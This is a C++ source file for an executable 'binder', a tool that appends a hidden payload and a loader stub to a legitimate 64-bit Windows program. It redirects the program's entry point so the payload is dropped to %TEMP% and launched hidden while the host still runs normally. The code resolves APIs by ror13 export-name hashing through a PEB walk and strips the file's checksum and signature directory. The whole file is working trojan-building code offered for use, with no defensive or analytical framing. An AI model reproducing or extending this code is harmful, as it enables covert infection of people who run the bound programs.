// binder — merges two PE32+ executables into one file.
//
// The payload and the drop-spawn stub go into a fresh section appended at the
// end of the host image; the host's AddressOfEntryPoint is retargeted at the
// stub, and the stub's params block is patched in the file. At run time the
// stub walks the PEB for kernel32, resolves six exports by ror13+add, writes
// the payload to %TEMP%, starts it hidden, then calls the host's original
// entry point and returns its code — so the host behaves normally.
//
// Everything is validated before a byte is written: not PE32+/AMD64, no room
// for another section header, bad alignment fields, non-PE payload — all fail
// closed with a message instead of emitting a broken image.
#include "binder.h"
#include "stub_blob.h"

#include <windows.h>

#include <algorithm>
#include <cstdint>
#include <cstring>
#include <fstream>
#include <system_error>
#include <vector>

namespace binder {
namespace {

namespace fs = std::filesystem;

// must match src/stub.c — the stub hashes these at resolve time
const char* kExportNames[6] = {"GetTempPathA", "GetTempFileNameA", "CreateFileA",
                               "WriteFile",    "CloseHandle",      "CreateProcessA"};

constexpr uint64_t kStubMagic = 0x42554C4C58535442ULL;
constexpr uint32_t kSecChars = 0x60000020u;  // CNT_CODE | MEM_EXECUTE | MEM_READ

// mirror of the blob's struct — must match src/stub.c or the patch lands wrong
struct StubParams {
    uint64_t magic;
    uint64_t payload_rva;
    uint64_t oep_rva;
    uint32_t payload_size;
    uint32_t hash[6];
};
static_assert(sizeof(StubParams) == 56, "params layout drifted from stub.c");

uint64_t align_up(uint64_t v, uint64_t a) {
    if (a == 0) return v;
    return (v + a - 1) / a * a;
}

uint16_t rd16(const std::vector<uint8_t>& d, size_t o) {
    return (uint16_t)((uint16_t)d[o] | (uint16_t)((uint16_t)d[o + 1] << 8));
}

uint32_t rd32(const std::vector<uint8_t>& d, size_t o) {
    return (uint32_t)d[o] | ((uint32_t)d[o + 1] << 8) | ((uint32_t)d[o + 2] << 16) |
           ((uint32_t)d[o + 3] << 24);
}

void wr16(std::vector<uint8_t>& d, size_t o, uint16_t v) {
    d[o] = (uint8_t)(v & 0xFF);
    d[o + 1] = (uint8_t)(v >> 8);
}

void wr32(std::vector<uint8_t>& d, size_t o, uint32_t v) {
    for (int i = 0; i < 4; ++i) d[o + i] = (uint8_t)((v >> (8 * i)) & 0xFF);
}

// same ror13+add the stub uses
uint32_t hash_name(const char* s) {
    uint32_t h = 0;
    for (const char* p = s; *p; ++p) {
        h = (h >> 13) | (h << 19);
        h += (uint8_t)*p;
    }
    return h;
}

bool read_all(const fs::path& p, std::vector<uint8_t>& out, std::wstring& err) {
    std::ifstream f(p, std::ios::binary | std::ios::ate);
    if (!f) {
        err = L"cannot open " + p.wstring();
        return false;
    }
    const std::streamoff n = f.tellg();
    // 2 GB ceiling: PE fields are 32-bit and the image has to stay addressable
    if (n <= 0 || n > (std::streamoff)0x7F000000) {
        err = L"bad file size: " + p.wstring();
        return false;
    }
    f.seekg(0, std::ios::beg);
    out.resize((size_t)n);
    if (!f.read(reinterpret_cast<char*>(out.data()), n)) {
        err = L"read failed: " + p.wstring();
        return false;
    }
    return true;
}

bool write_all(const fs::path& p, const std::vector<uint8_t>& d, std::wstring& err) {
    fs::path tmp = p;
    tmp += L".bindtmp";
    {
        std::ofstream f(tmp, std::ios::binary | std::ios::trunc);
        if (!f) {
            err = L"cannot write " + tmp.wstring();
            return false;
        }
        f.write(reinterpret_cast<const char*>(d.data()), (std::streamsize)d.size());
        if (!f) {
            err = L"write failed (disk full?)";
            std::error_code ec;
            fs::remove(tmp, ec);
            return false;
        }
    }
    std::error_code ec;
    fs::rename(tmp, p, ec);  // replaces an existing file
    if (ec) {
        err = L"cannot replace " + p.wstring() + L" (is it running?)";
        std::error_code ec2;
        fs::remove(tmp, ec2);
        return false;
    }
    return true;
}

}  // namespace

bool bind(const fs::path& host, const fs::path& payload, const fs::path& out,
          std::wstring& err) {
    std::vector<uint8_t> img, pay;
    if (!read_all(host, img, err)) return false;
    if (!read_all(payload, pay, err)) return false;

    // ---- host: DOS + PE32+ + AMD64, or the loader will not have us
    if (img.size() < 0x40 || img[0] != 'M' || img[1] != 'Z') {
        err = L"host is not an exe";
        return false;
    }
    const uint32_t pe = rd32(img, 0x3C);
    if (pe < 0x40 || (size_t)pe + 24 + 0xF0 > img.size()) {
        err = L"host has no PE header";
        return false;
    }
    if (rd32(img, pe) != 0x00004550u) {
        err = L"host PE signature is bad";
        return false;
    }
    const uint16_t nsec = rd16(img, pe + 6);
    const uint16_t optsz = rd16(img, pe + 20);
    if (rd16(img, pe + 4) != 0x8664u) {
        err = L"host must be a 64-bit exe";
        return false;
    }
    if (optsz < 0xF0) {
        err = L"host optional header is too small";
        return false;
    }
    const size_t opt = (size_t)pe + 24;
    if ((size_t)opt + optsz > img.size()) {
        err = L"host optional header is truncated";
        return false;
    }
    if (rd16(img, opt) != 0x20Bu) {
        err = L"host is not PE32+";
        return false;
    }
    if (nsec == 0 || nsec > 90) {
        err = L"host section count is out of range";
        return false;
    }

    const uint32_t sect_align = rd32(img, opt + 32);
    const uint32_t file_align = rd32(img, opt + 36);
    const uint32_t oep = rd32(img, opt + 16);
    const uint32_t size_of_image = rd32(img, opt + 56);
    const uint32_t size_of_headers = rd32(img, opt + 60);
    const auto pow2 = [](uint32_t v) { return v && (v & (v - 1)) == 0; };
    if (!pow2(sect_align) || !pow2(file_align) || file_align < 0x200 ||
        sect_align < file_align) {
        err = L"host alignment fields look wrong";
        return false;
    }

    const size_t table = opt + optsz;
    const size_t table_end = table + (size_t)nsec * 40;
    const size_t table_need = table_end + 40;
    if (table_need > size_of_headers || table_need > img.size()) {
        err = L"no room in the header for another section";
        return false;
    }

    // ---- walk the section table: first raw offset (header overlap check) and
    // the highest virtual address (where the new section starts)
    uint32_t first_raw = 0xFFFFFFFFu;
    uint64_t vend = 0;
    for (uint16_t i = 0; i < nsec; ++i) {
        const size_t s = table + (size_t)i * 40;
        const uint32_t vs = rd32(img, s + 8);
        const uint32_t va = rd32(img, s + 12);
        const uint32_t rs = rd32(img, s + 16);
        const uint32_t rp = rd32(img, s + 20);
        if (rs != 0 && rp != 0) first_raw = std::min(first_raw, rp);
        vend = std::max(vend, (uint64_t)va + std::max(vs, rs));
    }
    if (first_raw != 0xFFFFFFFFu && table_need > first_raw) {
        err = L"section table would overlap the first section's data";
        return false;
    }

    // ---- payload has to be something CreateProcessA can actually start
    if (pay.size() < 0x40 || pay[0] != 'M' || pay[1] != 'Z') {
        err = L"payload is not an exe";
        return false;
    }
    if (pay.size() > 0x7F000000u) {
        err = L"payload is too large";
        return false;
    }

    // ---- geometry for the new .bind section
    uint64_t new_va = std::max(align_up(vend, sect_align), (uint64_t)size_of_image);
    const uint64_t raw_ptr = align_up(img.size(), file_align);  // after any overlay
    const uint64_t vsize = (uint64_t)kStubSize + pay.size();
    const uint64_t rawsize = align_up(vsize, file_align);
    const uint64_t new_soi = align_up(new_va + vsize, sect_align);
    if (raw_ptr > 0x7F000000u || raw_ptr + rawsize > 0x7F000000u) {
        err = L"bound image would be too large";
        return false;
    }

    // ---- append stub + payload, zero-filling the alignment gap
    img.resize((size_t)(raw_ptr + rawsize), 0);
    std::memcpy(img.data() + raw_ptr, kStubBlob, kStubSize);
    std::memcpy(img.data() + raw_ptr + kStubSize, pay.data(), pay.size());

    // ---- patch the stub's params block in place
    StubParams sp{};
    sp.magic = kStubMagic;
    sp.payload_rva = new_va + kStubSize;
    sp.oep_rva = oep;
    sp.payload_size = (uint32_t)pay.size();
    for (int i = 0; i < 6; ++i) sp.hash[i] = hash_name(kExportNames[i]);
    std::memcpy(img.data() + raw_ptr + kStubParamsOff, &sp, sizeof sp);

    // ---- new section header, then the fields the loader reads
    const size_t sh = table_end;
    std::memset(img.data() + sh, 0, 40);
    static const char kName[8] = {'.', 'b', 'i', 'n', 'd', 0, 0, 0};
    std::memcpy(img.data() + sh, kName, 8);
    wr32(img, sh + 8, (uint32_t)vsize);
    wr32(img, sh + 12, (uint32_t)new_va);
    wr32(img, sh + 16, (uint32_t)rawsize);
    wr32(img, sh + 20, (uint32_t)raw_ptr);
    wr32(img, sh + 36, kSecChars);

    wr16(img, pe + 6, (uint16_t)(nsec + 1));
    wr32(img, opt + 16, (uint32_t)(new_va + kStubEntryOff));
    wr32(img, opt + 56, (uint32_t)new_soi);
    wr32(img, opt + 64, 0);  // checksum, stale once we touch the file
    // security directory (index 4) is a file offset into the old signature
    wr32(img, opt + 112 + 4 * 8, 0);
    wr32(img, opt + 112 + 4 * 8 + 4, 0);

    return write_all(out, img, err);
}

}  // namespace binder
